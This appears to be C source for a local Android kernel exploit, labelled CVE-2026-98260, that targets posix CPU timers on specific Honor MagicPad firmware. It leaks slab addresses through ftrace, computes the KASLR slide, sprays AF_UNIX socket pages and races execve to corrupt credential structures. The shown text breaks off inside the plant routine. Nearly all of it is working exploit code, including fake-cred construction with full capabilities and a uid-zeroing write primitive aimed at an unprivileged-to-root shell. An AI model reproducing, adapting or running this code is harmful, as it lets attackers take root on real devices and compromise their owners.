/*
 * SPDX-License-Identifier: MIT
 * Copyright (C) 2026 woshigenm <woshigenm@gmail.com>
 */

/*
 * CVE-2026-98260 - posix cpu timers: unprivileged uid-0 shell
 * Target : Honor MagicPad3 Pro 13.3 YLP-W00 / MagicOS 10.0.0,
 *          11.0.0.109 or 11.0.0.117(SP4)
 * Kernel : 6.12.38-android16-5-gfde7767f6ef6-abogki481467632-4k (verified)
 *          6.12.58-android16-6-g3a7ac1674240-abogki541502914-4k (verified)
 *          6.12.58-android16-6-g142ddad31e60-abogki576095858-4k (static, 117)
 * SELinux: Enforcing
 * Patches: absent
 * Mitig. : KASLR=on SMEP=on SMAP=on PAN=on; KASAN compiled but disabled
 * Status : EXP(root shell) - shell executes as uid 0 under SELinux
 *
 * Instead of pointing the task at a fake cred (exp.c), this stage modifies a
 * real cred in place.  A child execs this binary; the exec allocates a private
 * cred (cred_jar, bytes_req 0xb8, call-site low21 from the profile:
 * 0x19c474 on 11.0.0.109, 0x1935e4 on 11.0.0.117) which is leaked
 * from the kmem trace.  The child blocks on a pipe while the stale timer node
 * is reaped against a payload whose single rb_erase writes
 *
 *     [cred + 8] = 0          (uid/gid of the exec'd child)
 *
 * With cred->uid now 0, the child calls setuid(0): the kernel accepts it
 * without CAP_SETUID because kuid == old->uid, and sets euid/fsuid to 0.
 * cred == real_cred stays true, the SELinux blob stays valid, and execve of
 * /system/bin/sh copies the cred through the normal commit_creds path.
 *
 * The resulting task is uid 0 inside u:r:shell:s0 with the exec capability
 * fixup (bounding set only), so it owns root files by DAC but has no
 * CAP_DAC_OVERRIDE; it is not unrestricted system root.
 *
 * Default action prints id and the context; pass "shell" for an interactive
 * shell.  On any unverified state the process parks without reaping.  A
 * failed plant leaves a zombie behind; a keeper parent (lifecycle.h) and a
 * separate session keep it alive, and a closed stdout pipe cannot kill it.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdarg.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <poll.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdatomic.h>
#include <time.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <sys/prctl.h>
#include <sys/stat.h>

#include "vuln_precheck.h"
#include "trace_ids.h"
#include "lifecycle.h"

#define TR "/sys/kernel/tracing"
#define CPU_TRIG 2
#define NTIMERS 4096
#define VICTIM_IDX 2048
static int g_victim_idx = VICTIM_IDX;
#define PREFILL_TIMERS 4096
#define HELPER_STACK (1 << 20)
#define READERS 48
#define PAGE 4096UL
/*
 * A stream send of exactly 8192 bytes hits unix_stream_sendmsg() with
 * data_len = 8192 (size - SKB_MAX_HEAD(0) = 8192 - 3776, page aligned and
 * clamped to size), header_len = 0.  alloc_skb_with_frags() therefore asks
 * the buddy allocator for one order-1 block per message, which emits
 * mm_page_alloc(order=1) -- order-0 allocations are served from the
 * per-CPU lists and never traced.  AF_UNIX sets sk_allocation to
 * GFP_KERNEL_ACCOUNT on 5.15, so the page carries __GFP_ACCOUNT (0x400000).
 * The payload starts at page offset 0, so a byte at (V & 0x1fff) + 0x78
 * lands exactly on the stale timer node.
 */
#define SOCKBUF 8192
#define MAX_SOCKS 1024

#define STATIC_TIMER_SITE (cve98260_active_profile->timer_site)
#define TIMER_SITE_LOW21  (cve98260_active_profile->timer_low21)
#define TIMER_REQ         (cve98260_active_profile->timer_req)
#define TIMER_ALLOC       (cve98260_active_profile->timer_alloc)

#define CRED_SITE_LOW21 (cve98260_active_profile->cred_low21)
#define CRED_REQ        (cve98260_active_profile->cred_req)
#define CRED_ALLOC      (cve98260_active_profile->cred_alloc)
#define CRED_UID_OFF    (cve98260_active_profile->cred_uid_off)

#define TASK_SITE_LOW21    (cve98260_active_profile->task_low21)
#define STATIC_INIT_CRED   (cve98260_active_profile->init_cred)
#define TASK_CRED_OFF      (cve98260_active_profile->task_cred_off)
#define TASK_REAL_CRED_OFF (cve98260_active_profile->task_real_cred_off)
#define CAP_SYS_MODULE_BIT (1ULL << 16)
#define CAP_SYS_ADMIN_BIT  (1ULL << 21)
#define HELPER_MAGIC       0x57595353

#define CHILD_HELLO 0x52445931
#define CHILD_MAGIC 0x50474552

struct ev {
    unsigned type;
    int pid;
    unsigned long long site, ptr, req, alloc;
    unsigned long long pfn;
    unsigned order;
    unsigned long long gfp;
    unsigned long long tstamp;
};

struct child_report {
    int magic;
    int uid, euid;
    int setuid_ret, setuid_errno;
    int ruid, reuid, rsuid;
};

static _Atomic int g_exec_tid, g_target_tgid;
static int g_ready_w = -1, g_ack_r = -1, g_tid_w = -1, g_kill_w = -1;
static int g_cpu = CPU_TRIG;
static unsigned long long g_base;
static unsigned long long g_slide;
static int g_held;

static void logf(const char *fmt, ...)
{
    va_list ap, ap2;

    va_start(ap, fmt);
    vprintf(fmt, ap);
    if (cve_lifecycle_log_fd >= 0) {
        va_copy(ap2, ap);
        vdprintf(cve_lifecycle_log_fd, fmt, ap2);
        va_end(ap2);
    }
    va_end(ap);
    (void)fsync(STDOUT_FILENO);
    if (cve_lifecycle_log_fd >= 0)
        (void)fsync(cve_lifecycle_log_fd);
}

static int wr(const char *p, const char *s)
{
    int fd = open(p, O_WRONLY);
    if (fd < 0) return -1;
    int r = write(fd, s, strlen(s));
    close(fd);
    return r < 0 ? -1 : 0;
}
static void pin(int cpu)
{
    cpu_set_t set; CPU_ZERO(&set); CPU_SET(cpu, &set);
    sched_setaffinity(0, sizeof(set), &set);
}
static unsigned u32(const unsigned char *b, size_t o){unsigned v;memcpy(&v,b+o,4);return v;}
static unsigned long long u64(const unsigned char *b, size_t o){unsigned long long v;memcpy(&v,b+o,8);return v;}

static void enable_events(void)
{
    static const char *evs[] = {
        "enable_event:kmem:kmem_cache_alloc\n",
        "enable_event:kmem:mm_page_free\n",
        "enable_event:kmem:mm_page_alloc\n",
    };
    for (unsigned i = 0; i < sizeof(evs)/sizeof(evs[0]); i++)
        wr(TR "/events/kmem/rss_stat/trigger", evs[i]);
}

static void drain_cpu(int cpu)
{
    unsigned char tmp[65536];
    char path[128];
    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0) return;
    while (read(fd, tmp, sizeof(tmp)) > 0)
        ;
    close(fd);
}
static void trace_start(void)
{
    wr(TR "/tracing_on", "0");
    wr(TR "/trace", "\n");
    drain_cpu(g_cpu);
    wr(TR "/tracing_on", "1");
}
static void trace_stop(void) { wr(TR "/tracing_on", "0"); }

/*
 * Android ships a tiny per-CPU ring (7 KB here), so a single plant attempt
 * overruns it while the exec thread creates its 4096 timers and the victim
 * allocation is lost.  Enlarge it once; the setting is global per CPU.
 */
static void setup_trace_buffer(void)
{
    char buf[64];
    int fd;

    wr(TR "/tracing_on", "0");
    wr(TR "/buffer_size_kb", "8192");
    fd = open(TR "/buffer_size_kb", O_RDONLY);
    if (fd >= 0) {
        ssize_t r = read(fd, buf, sizeof(buf) - 1);
        close(fd);
        if (r > 0) {
            buf[r] = 0;
            logf("[trace] buffer_size_kb=%s", buf);
        }
    }
}

static long read_cpu(int cpu, unsigned char *buf, size_t cap)
{
    char path[128]; size_t tot = 0;
    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0) return -1;
    while (tot < cap) {
        ssize_t r = read(fd, buf + tot, cap - tot);
        if (r <= 0) break;
        tot += (size_t)r;
    }
    close(fd);
    return (long)tot;
}

static int parse_events(const unsigned char *b, size_t n, struct ev *out, int max)
{
    int cnt = 0;
    for (size_t base = 0; base + PAGE <= n; base += PAGE) {
        unsigned long long commit = u64(b, base + 8);
        unsigned long long ts = u64(b, base);
        size_t o = base + 16, end = base + 16 + commit;
        if (end > base + PAGE) end = base + PAGE;
        while (o + 4 <= end) {
            unsigned hdr = u32(b, o), tl = hdr & 31, td = hdr >> 5;
            size_t total; int data = 0;
            if (tl == 29) {
                if (!td) break;
                total = 4 + u32(b, o + 4);
                ts += ((unsigned long long)u32(b, o + 4) << 27) | td;
            } else if (tl == 30) {
                total = 8;
                ts = ((unsigned long long)u32(b, o + 4) << 27) | td;
            } else if (tl == 31) {
                total = 8;
            } else if (tl == 0) {
                total = 4 + u32(b, o + 4);
                data = 1;
                ts += td;
            } else {
                total = 4 + tl * 4;
                data = 1;
                ts += td;
            }
            size_t p = o + (tl == 0 ? 8 : 4);
            if (data && total >= 28 && p + 28 <= end && cnt < max) {
                unsigned type = u32(b, p) & 0xffff;
                if (type == EV_KMEM_CACHE_ALLOC || type == EV_KMALLOC) {
                    struct ev *e = &out[cnt++];
                    e->type = type;
                    e->tstamp = ts;
                    memcpy(&e->pid, b + p + 4, 4);
                    e->site = u64(b, p + 8);
                    e->ptr = u64(b, p + 16);
                    e->req = u64(b, p + 24);
                    e->alloc = u64(b, p + 32);
                } else if (type == EV_MM_PAGE_FREE || type == EV_MM_PAGE_ALLOC) {
                    struct ev *e = &out[cnt++];
                    e->type = type;
                    e->tstamp = ts;
                    memcpy(&e->pid, b + p + 4, 4);
                    e->pfn = u64(b, p + 8);
                    e->order = u32(b, p + 16);
                    e->gfp = u64(b, p + 24);
                }
            }
            if (total < 4) break;
            o += total;
        }
    }
    return cnt;
}

static unsigned long long calibrate_base(unsigned char *raw, struct ev *evs)
{
    unsigned long long hist[64] = {0}; int hcnt[64] = {0}; int hc = 0;
    unsigned long long recent[32] = {0}; int rn = 0;
    unsigned long long timer_site = 0;
    unsigned long long best = 0;
    int made = 0, bestc = 0;

    /*
     * The posix_timers slab keeps freed objects cached, so a previous run
     * (or an earlier probe) can satisfy the calibration allocations without
     * touching buddy at all.  Allocate in growing rounds until fresh
     * order-1 slab pages show up; the callers keep these timers alive so the
     * target's own 4096 allocations still come from fresh pages.
     */
    for (int round = 0; round < 4 && bestc < 4; round++) {
        trace_start();
        for (int i = 0; i < 2048; i++) {
            struct sigevent ev; timer_t t;

            memset(&ev, 0, sizeof(ev)); ev.sigev_notify = SIGEV_NONE;
            if (timer_create(CLOCK_MONOTONIC, &ev, &t))
                break;
            made++;
        }
        usleep(3000);
        trace_stop();
        long n = read_cpu(g_cpu, raw, 32u << 20);
        int c = n > 0 ? parse_events(raw, (size_t)n, evs, 300000) : 0;

        for (int i = 0; i < c; i++) {
            if (evs[i].type == EV_MM_PAGE_ALLOC && evs[i].order == 1) {
                if (rn < 32) recent[rn++] = evs[i].pfn;
                else {
                    memmove(recent, recent + 1, 31 * sizeof(recent[0]));
                    recent[31] = evs[i].pfn;
                }
            } else if (evs[i].type == EV_KMEM_CACHE_ALLOC &&
                       (evs[i].site & 0x1fffff) == TIMER_SITE_LOW21 && rn) {
                unsigned long long slab = evs[i].ptr & ~0x1fffULL;

                if (!timer_site)
                    timer_site = evs[i].site;
                for (int j = 0; j < rn; j++) {
                    unsigned long long b = slab - (recent[j] << 12);
                    int f = 0;
                    for (int k = 0; k < hc; k++)
                        if (hist[k] == b) { hcnt[k]++; f = 1; break; }
                    if (!f && hc < 64) { hist[hc] = b; hcnt[hc] = 1; hc++; }
                }
            }
        }
        best = 0; bestc = 0;
        for (int k = 0; k < hc; k++)
            if (hcnt[k] > bestc) { bestc = hcnt[k]; best = hist[k]; }
        logf("[base] round=%d made=%d best=%#llx count=%d\n",
               round, made, best, bestc);
    }
    if (timer_site)
        logf("[base] timer_site=%#llx slide=%#llx\n",
               timer_site, timer_site - STATIC_TIMER_SITE);
    g_slide = timer_site ? timer_site - STATIC_TIMER_SITE : 0;
    return bestc >= 4 ? best : 0;
}

static void kick_rss(void)
{
    size_t n = (size_t)32 << 20;
    char *p = mmap(NULL, n, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

    if (p == MAP_FAILED)
        return;
    for (size_t i = 0; i < n; i += PAGE)
        p[i] = 1;
    munmap(p, n);
}

static timer_t *g_prefill;
static int g_prefill_n;

static void prefill_timers(int n)
{
    struct sigevent ev;

    g_prefill = calloc((size_t)n, sizeof(*g_prefill));
    if (!g_prefill)
        return;
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (int i = 0; i < n; i++) {
        if (timer_create(CLOCK_MONOTONIC, &ev, &g_prefill[i]))
            break;
    }
    g_prefill_n = n;
}

/*
 * On 5.15 exec_mmap()'s only interruptible lock is
 * signal->exec_update_lock (down_write_killable); mmap_read_lock(old_mm)
 * is plain and uninterruptible there, unlike 6.12 which the exploit was
 * written for.  The rwsem read side is taken by mm_access(), i.e. by
 * /proc/<pid>/mem opens, so a tight open/close loop from several CPUs is
 * what actually keeps the lock busy when execve() reaches exec_mmap().
 */
static pid_t g_readers[READERS];
static int g_reader_n;

static void start_readers(int target)
{
    /* CPU 2 runs the exec'ing thread and must stay free. */
    static const int cpus[7] = { 0, 1, 3, 4, 5, 6, 7 };
    char path[64];

    snprintf(path, sizeof(path), "/proc/%d/mem", target);
    for (int i = 0; i < READERS; i++) {
        pid_t p = fork();

        if (p == 0) {
            int first = 1;

            pin(cpus[i % 7]);
            for (;;) {
                int fd = open(path, O_RDONLY);

                if (first) {
                    first = 0;
                    logf("[reader] %d open=%s\n", i, fd >= 0 ? "ok" : "fail");
                }
                if (fd >= 0)
                    close(fd);
            }
        }
        if (p > 0)
            g_readers[g_reader_n++] = p;
    }
}

static void stop_readers(void)
{
    for (int i = 0; i < g_reader_n; i++)
        kill(g_readers[i], SIGKILL);
    for (int i = 0; i < g_reader_n; i++)
        waitpid(g_readers[i], NULL, 0);
    g_reader_n = 0;
}

static int killer_fn(void *x)
{
    int tid, tgid;
    (void)x;
    /* Stay off the exec CPU: the probe must run right after de_thread(). */
    pin(0);
    while (!(tid = atomic_load(&g_exec_tid))) sched_yield();
    tgid = atomic_load(&g_target_tgid);
    for (;;) {
        long r = syscall(SYS_tgkill, tgid, tid, 0);
        if (r < 0 && errno == ESRCH) break;
    }
    /*
     * Tell the parent to open the spray before the kill is queued: the slab
     * page is handed back by exit_itimers() inside do_exit(), so the burst
     * has to be allocating already, not 10-40 ms later after waitid() sees
     * the zombie.
     */
    if (g_kill_w >= 0) {
        char k = 'K';
        (void)write(g_kill_w, &k, 1);
    }
    syscall(SYS_tgkill, tgid, tgid, SIGKILL);
    _exit(0);
}
static int spawn_vm_helper(int (*fn)(void *))
{
    void *st = mmap(NULL, HELPER_STACK, PROT_READ | PROT_WRITE,
                    MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (st == MAP_FAILED) return -1;
    int p = clone(fn, (char *)st + HELPER_STACK, CLONE_VM | SIGCHLD, NULL);
    if (p < 0) munmap(st, HELPER_STACK);
    return p;
}

static void *exec_thread(void *x)
{
    struct sigevent ev_none, ev_victim;
    struct itimerspec dormant;
    char b = 'R', ack;
    char *const argv[] = { (char *)"", NULL };
    char *const envp[] = { NULL };
    (void)x;
    pin(2);
    prctl(PR_SET_NAME, "yexec", 0, 0, 0);
    memset(&ev_none, 0, sizeof(ev_none));
    ev_none.sigev_notify = SIGEV_NONE;
    memset(&ev_victim, 0, sizeof(ev_victim));
    ev_victim.sigev_notify = SIGEV_SIGNAL;
    ev_victim.sigev_signo = SIGRTMIN;
    memset(&dormant, 0, sizeof(dormant));
    dormant.it_value.tv_sec = 3600;

    if (write(g_ready_w, &b, 1) != 1) _exit(117);
    if (read(g_ack_r, &ack, 1) != 1) _exit(118);

    for (int i = 0; i < NTIMERS; i++) {
        timer_t t;
        struct sigevent *e = (i == g_victim_idx) ? &ev_victim : &ev_none;
        if (timer_create(CLOCK_THREAD_CPUTIME_ID, e, &t)) _exit(120);
        if (i == g_victim_idx && timer_settime(t, 0, &dormant, NULL)) _exit(121);
    }
    {
        int tid = (int)syscall(SYS_gettid);
        atomic_store(&g_exec_tid, tid);
        if (write(g_tid_w, &tid, sizeof(tid)) != sizeof(tid)) _exit(122);
    }
    for (volatile unsigned long i = 0; i < 5000000UL; i++)
        __asm__ volatile("" ::: "memory");
    execve("/proc/self/exe", argv, envp);
    _exit(123);
}

static void run_target(void)
{
    pthread_t th;
    sigset_t set;
    atomic_store(&g_target_tgid, (int)getpid());
    pin(2);
    if (spawn_vm_helper(killer_fn) < 0) _exit(112);
    sigemptyset(&set); sigaddset(&set, SIGRTMIN);
    pthread_sigmask(SIG_BLOCK, &set, NULL);
    if (pthread_create(&th, NULL, exec_thread, NULL)) _exit(114);
    for (;;) sched_yield();
}

static int wait_zombie(pid_t pid, siginfo_t *si)
{
    struct timespec pause = { .tv_nsec = 10000000 };
    for (int i = 0; i < 400; i++) {
        memset(si, 0, sizeof(*si));
        if (waitid(P_PID, (id_t)pid, si, WEXITED | WNOHANG | WNOWAIT))
            return -1;
        if (si->si_pid == pid) return 0;
        nanosleep(&pause, NULL);
    }
    return -1;
}

static long now_ms(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (long)ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
}

static void park_forever(const char *why)
{
    logf("PARKED=1\n");
    logf("[!] %s -- parking without reap (zombie held)\n", why);
    fflush(stdout);
    for (;;)
        pause();
}

static void build_zero(unsigned char *buf, size_t off, unsigned long long S)
{
    memset(buf, 0, SOCKBUF);
    *(unsigned long long *)(buf + off + 0x10) = S;
}

/*
 * rbtree case 1 with a single left child copies __rb_parent_color into the
 * child's __rb_parent_color (lib/rbtree.c, __rb_erase_augmented).  Make the
 * child the target field and the parent color the value to store: rb_erase()
 * then performs *(u64 *)target = value.  The parent itself is only used for
 * __rb_change_child(), which writes into our own sprayed page.
 */
static void build_ptr(unsigned char *buf, size_t off, unsigned long long value,
                      unsigned long long target)
{
    memset(buf, 0, SOCKBUF);
    *(unsigned long long *)(buf + off + 0x00) = value;
    *(unsigned long long *)(buf + off + 0x10) = target;
}

/*
 * Same pointer write, but the value points at a complete fake cred (and a fake
 * SELinux task_security_struct) placed next to the timer node in the sprayed
 * page.  Everything the LSM and the cred helpers touch lives in that page: no
 * global object is corrupted and no pointer is NULL.
 */
#define CAP_FULL 0x1ffffffffffULL

static void build_cred(unsigned char *buf, size_t node, size_t cred, size_t tsec,
                       size_t zero, unsigned long long base,
                       unsigned long long target)
{
    unsigned long long cred_va = base + cred;
    unsigned long long tsec_va = base + tsec;
    unsigned long long zero_va = base + zero;

    memset(buf, 0, SOCKBUF);
    *(unsigned long long *)(buf + node + 0x00) = cred_va; /* stored into target */
    *(unsigned long long *)(buf + node + 0x10) = target;  /* rb_left */

    /*
     * cred->usage shares its 8 bytes with rb_node.__rb_parent_color.  Point it
     * at a zeroed scratch node inside the same page: when cleanup_timerqueue()
     * later "erases" the fake cred, rb_parent() lands on zeros instead of a
     * wild address, so the loop terminates safely.
     */
    *(unsigned long long *)(buf + cred + 0x00) = zero_va;  /* usage / rb parent */
    /* uid +4 is the high half of zero_va; a follow-up zero write fixes it. */
    *(unsigned long long *)(buf + cred + 0x28) = CAP_FULL; /* cap_inheritable */
    *(unsigned long long *)(buf + cred + 0x30) = CAP_FULL; /* cap_permitted */
    *(unsigned long long *)(buf + cred + 0x38) = CAP_FULL; /* cap_effective */
    *(unsigned long long *)(buf + cred + 0x40) = CAP_FULL; /* cap_bset */
    *(unsigned long long *)(buf + cred + 0x48) = CAP_FULL; /* cap_ambient */
    *(unsigned long long *)(buf + cred + 0x78) = tsec_va;  /* security */
    *(unsigned long long *)(buf + cred + 0x80) =
        cve98260_active_profile->root_user + g_slide;
    *(unsigned long long *)(buf + cred + 0x88) =
        cve98260_active_profile->init_user_ns + g_slide;
    *(unsigned long long *)(buf + cred + 0x90) =
        cve98260_active_profile->init_ucounts + g_slide;
    *(unsigned long long *)(buf + cred + 0x98) =
        cve98260_active_profile->init_groups + g_slide;

    /* struct task_security_struct: SECINITSID_KERNEL (1) */
    *(unsigned int *)(buf + tsec + 0x00) = 1;
    *(unsigned int *)(buf + tsec + 0x04) = 1;

    (void)zero_va;
}

#define SPRAY_THREADS 5
#define SPRAY_SOCKS 2048
#define SPRAY_WRITES 8000
static _Atomic int g_burst, g_stop_spray;
static int g_pool[SPRAY_SOCKS][2];
static int g_pool_n;
static int g_rawfd[8] = { -1, -1, -1, -1, -1, -1, -1, -1 };

struct spray_arg {
    unsigned char *payload;
    int sock_first, sock_count, cpu, idx;
};
static _Atomic int g_spray_tid[SPRAY_THREADS];

static int is_spray_tid(int pid)
{
    for (int i = 0; i < SPRAY_THREADS; i++)
        if (atomic_load(&g_spray_tid[i]) == pid)
            return 1;
    return 0;
}

static void ensure_pool(void)
{
    int snd = 16 << 20;

    if (g_pool_n)
        return;
    for (int i = 0; i < SPRAY_SOCKS; i++) {
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, g_pool[i]))
            break;
        setsockopt(g_pool[i][0], SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
        setsockopt(g_pool[i][1], SOL_SOCKET, SO_RCVBUF, &snd, sizeof(snd));
        g_pool_n++;
    }
    if (!g_pool_n)
        park_forever("no spray sockets");
}

static void ensure_raw(void)
{
    for (int cpu = 0; cpu < 8; cpu++) {
        char path[128];

        if (g_rawfd[cpu] >= 0)
            continue;
        snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
        g_rawfd[cpu] = open(path, O_RDONLY | O_NONBLOCK);
    }
}

/*
 * Drop every queued message so the next plant attempt starts with empty
 * socket buffers: a failed burst can leave hundreds of MB of payload pages
 * pinned in the receive queues.  Nothing points into that data unless the
 * attempt succeeded, so draining is safe between attempts.
 */
static int g_keep_pool;

static void drain_pool(void)
{
    static unsigned char tmp[65536];

    /* caps stage: the fake cred lives in a sprayed page, keep it pinned */
    if (g_keep_pool)
        return;

    for (int i = 0; i < g_pool_n; i++) {
        for (;;) {
            ssize_t r = recv(g_pool[i][1], tmp, sizeof(tmp), MSG_DONTWAIT);

            if (r <= 0)
                break;
        }
    }
}

static long read_fd(int fd, unsigned char *buf, size_t cap)
{
    size_t tot = 0;

    if (fd < 0)
        return 0;
    while (tot < cap) {
        ssize_t r = read(fd, buf + tot, cap - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    return (long)tot;
}

/*
 * Non-destructive page-lifetime diagnostic.
 *
 * Allocate a full posix_timers_cache slab with ordinary CLOCK_MONOTONIC
 * timers, delete them (no exec failure, no stale timer), then watch the
 * freed order-1 slab pfn for 60 s.  This classifies whether an order-2
 * allocation that steals the page is short-lived or long-lived.
 */
static int page_lifetime_test(unsigned char *raw, struct ev *evs)
{
    timer_t *timers = calloc(PREFILL_TIMERS, sizeof(*timers));
    unsigned long long *ptrs = calloc(PREFILL_TIMERS, sizeof(*ptrs));
    struct sigevent sev;
    int nt = 0, np = 0;
    unsigned long long V = 0, target_pfn, slab_pfn;
    long n;
    int c;

    if (!timers || !ptrs)
        return 1;
    memset(&sev, 0, sizeof(sev));
    sev.sigev_notify = SIGEV_NONE;
    trace_start();
    for (; nt < PREFILL_TIMERS; nt++)
        if (timer_create(CLOCK_MONOTONIC, &sev, &timers[nt]))
            break;
    usleep(20000);
    trace_stop();
    n = read_cpu(g_cpu, raw, 48u << 20);
    c = n > 0 ? parse_events(raw, (size_t)n, evs, 400000) : 0;
    for (int i = 0; i < c && np < PREFILL_TIMERS; i++)
        if (evs[i].type == EV_KMEM_CACHE_ALLOC &&
            evs[i].pid == (int)getpid() &&
            (evs[i].site & 0x1fffff) == TIMER_SITE_LOW21 &&
            evs[i].req == TIMER_REQ && evs[i].alloc == TIMER_ALLOC)
            ptrs[np++] = evs[i].ptr;
    for (int i = 0; i < np && !V; i++) {
        unsigned long long slab = ptrs[i] & ~0x1fffULL;
        int own = 0;

        for (int j = 0; j < np; j++)
            if ((ptrs[j] & ~0x1fffULL) == slab)
                own++;
        if (own == 32)
            V = ptrs[i];
    }
    if (!V) {
        logf("[-] pagelifetime: no full slab (timers=%d recs=%d)\n", nt, np);
        for (int i = 0; i < nt; i++)
            timer_delete(timers[i]);
        free(timers); free(ptrs);
        return 1;
    }
    target_pfn = (V - g_base) >> 12;
    slab_pfn = target_pfn & ~1ULL;
    logf("[page] V=%#llx pfn=%#llx slab=%#llx timers=%d recs=%d\n",
           V, target_pfn, slab_pfn, nt, np);

    ensure_raw();
    trace_start();
    for (int i = 0; i < nt; i++)
        timer_delete(timers[i]);
    free(timers); free(ptrs);

    long t0 = now_ms();
    int freed = 0;
    unsigned long long free_ts = 0, alloc_ts = 0, next_free_ts = 0;
    int free_cpu = -1;
    while (!freed && now_ms() - t0 < 60000) {
        for (int cpu = 0; cpu < 8 && !freed; cpu++) {
            long m = read_fd(g_rawfd[cpu], raw, 32u << 20);
            int k = m > 0 ? parse_events(raw, (size_t)m, evs, 400000) : 0;

            for (int j = 0; j < k; j++)
                if (evs[j].type == EV_MM_PAGE_FREE && evs[j].order == 1 &&
                    evs[j].pfn == slab_pfn) {
                    freed = 1;
                    free_ts = evs[j].tstamp;
                    free_cpu = cpu;
                    break;
                }
        }
        if (!freed)
            usleep(1000);
    }
    logf("[page] freed=%d after %ldms free_ts=%llu cpu=%d\n",
           freed, now_ms() - t0, free_ts, free_cpu);
    if (!freed) {
        trace_stop();
        return 1;
    }

    /*
     * A movable anonymous fault is the direct pageblock-type probe: if the
     * freed slab page is in a MOVABLE pageblock, this large fault stream
     * should eventually allocate the target pfn (possibly order-0).
     */
    {
        size_t alen = 256UL << 20;
        unsigned char *ap = mmap(NULL, alen, PROT_READ | PROT_WRITE,
                                 MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

        if (ap != MAP_FAILED) {
            logf("[page] anon_touch len=%zu\n", alen);
            for (size_t i = 0; i < alen; i += PAGE)
                ap[i] = 1;
        }
    }
    /*
     * Reclaimable-slab probe: dentry/inode objects are charged to
     * SLAB_RECLAIM_ACCOUNT, so their slab pages come from RECLAIMABLE
     * pageblocks.  If the target page lives in such a pageblock, this file
     * storm should be able to allocate it.
     */
    {
        int made = 0, fd;
        char path[128];

        (void)mkdir("/data/local/tmp/cve98260", 0700);
        (void)mkdir("/data/local/tmp/cve98260/pgspray", 0700);
        for (int i = 0; i < 20000; i++) {
            snprintf(path, sizeof(path), "/data/local/tmp/cve98260/pgspray/f%05d", i);
            fd = open(path, O_CREAT | O_RDWR, 0600);
            if (fd < 0)
                break;
            close(fd);
            made++;
        }
        logf("[page] dentry_spray files=%d\n", made);
    }
    t0 = now_ms();
    while (now_ms() - t0 < 60000) {
        for (int cpu = 0; cpu < 8; cpu++) {
            long m = read_fd(g_rawfd[cpu], raw, 32u << 20);
            int k = m > 0 ? parse_events(raw, (size_t)m, evs, 400000) : 0;

            for (int j = 0; j < k; j++) {
                if (evs[j].type == EV_MM_PAGE_ALLOC &&
                    (evs[j].pfn == slab_pfn || evs[j].pfn == target_pfn)) {
                    if (!alloc_ts) {
                        alloc_ts = evs[j].tstamp;
                        logf("[page] alloc order=%u pfn=%#llx gfp=%#llx "
                               "dt_ns=%lld cpu=%d\n",
                               evs[j].order, evs[j].pfn, evs[j].gfp,
                               (long long)(alloc_ts - free_ts), cpu);
                    }
                } else if (evs[j].type == EV_MM_PAGE_FREE &&
                           (evs[j].pfn == slab_pfn ||
                            evs[j].pfn == target_pfn)) {
                    if (!next_free_ts) {
                        next_free_ts = evs[j].tstamp;
                        logf("[page] next_free order=%u pfn=%#llx "
                               "dt_alloc_ns=%lld cpu=%d\n",
                               evs[j].order, evs[j].pfn,
                               (long long)(next_free_ts - alloc_ts), cpu);
                    }
                }
            }
        }
        usleep(1000);
    }
    logf("[page] done alloc=%llu next_free=%llu\n",
           alloc_ts, next_free_ts);
    trace_stop();
    return 0;
}

static void *spray_thread(void *x)
{
    struct spray_arg *a = x;
    int w = 0;

    pin(a->cpu);
    atomic_store(&g_spray_tid[a->idx], (int)syscall(SYS_gettid));
    while (!atomic_load(&g_burst))
        sched_yield();
    while (!atomic_load(&g_stop_spray) && w < SPRAY_WRITES) {
        int k = a->sock_first + (w % a->sock_count);

        (void)write(g_pool[k][0], a->payload, SOCKBUF);
        w++;
    }
    return NULL;
}

struct plant_res {
    unsigned long long V, A, slab_pfn, slide;
    unsigned long long cred_va;
    int ok;
};

static void scan_plant_trace(unsigned long long slab_pfn, int *free_seen,
                             int *hit, unsigned long long *hit_gfp,
                             unsigned char *raw, struct ev *evs)
{
    for (int cpu = 0; cpu < 8 && !*hit; cpu++) {
        long m = read_fd(g_rawfd[cpu], raw, 32u << 20);
        int k = m > 0 ? parse_events(raw, (size_t)m, evs, 400000) : 0;

        for (int j = 0; j < k; j++) {
            if (evs[j].type == EV_MM_PAGE_FREE && evs[j].order == 1 &&
                evs[j].pfn == slab_pfn) {
                *free_seen = 1;
            } else if (evs[j].type == EV_MM_PAGE_ALLOC && evs[j].order == 1 &&
                       evs[j].pfn == slab_pfn && evs[j].gfp != 0 &&
                       is_spray_tid(evs[j].pid)) {
                *hit = 1;
                *hit_gfp = evs[j].gfp;
            }
        }
    }
}

static void run_plant(unsigned long long target, int tag, int mode,
                      unsigned long long value, struct plant_res *res,
                      unsigned char *raw, struct ev *evs)
{
    int ready_p[2], ack_p[2], tid_p[2], kill_p[2];
    siginfo_t si;
    int zombie = 0, free_seen = 0, hit = 0, recs = 0, slab_own = 0;
    int vulnerable = 0;
    int per, etid = 0;
    unsigned long long hit_gfp = 0, V = 0, site0 = 0, slide, pfn, slab_pfn;
    unsigned char *payload = NULL;
    pthread_t th[SPRAY_THREADS];
    struct spray_arg args[SPRAY_THREADS];
    long t0, t_zombie = 0;

    memset(res, 0, sizeof(*res));
    memset(&si, 0, sizeof(si));
    /*
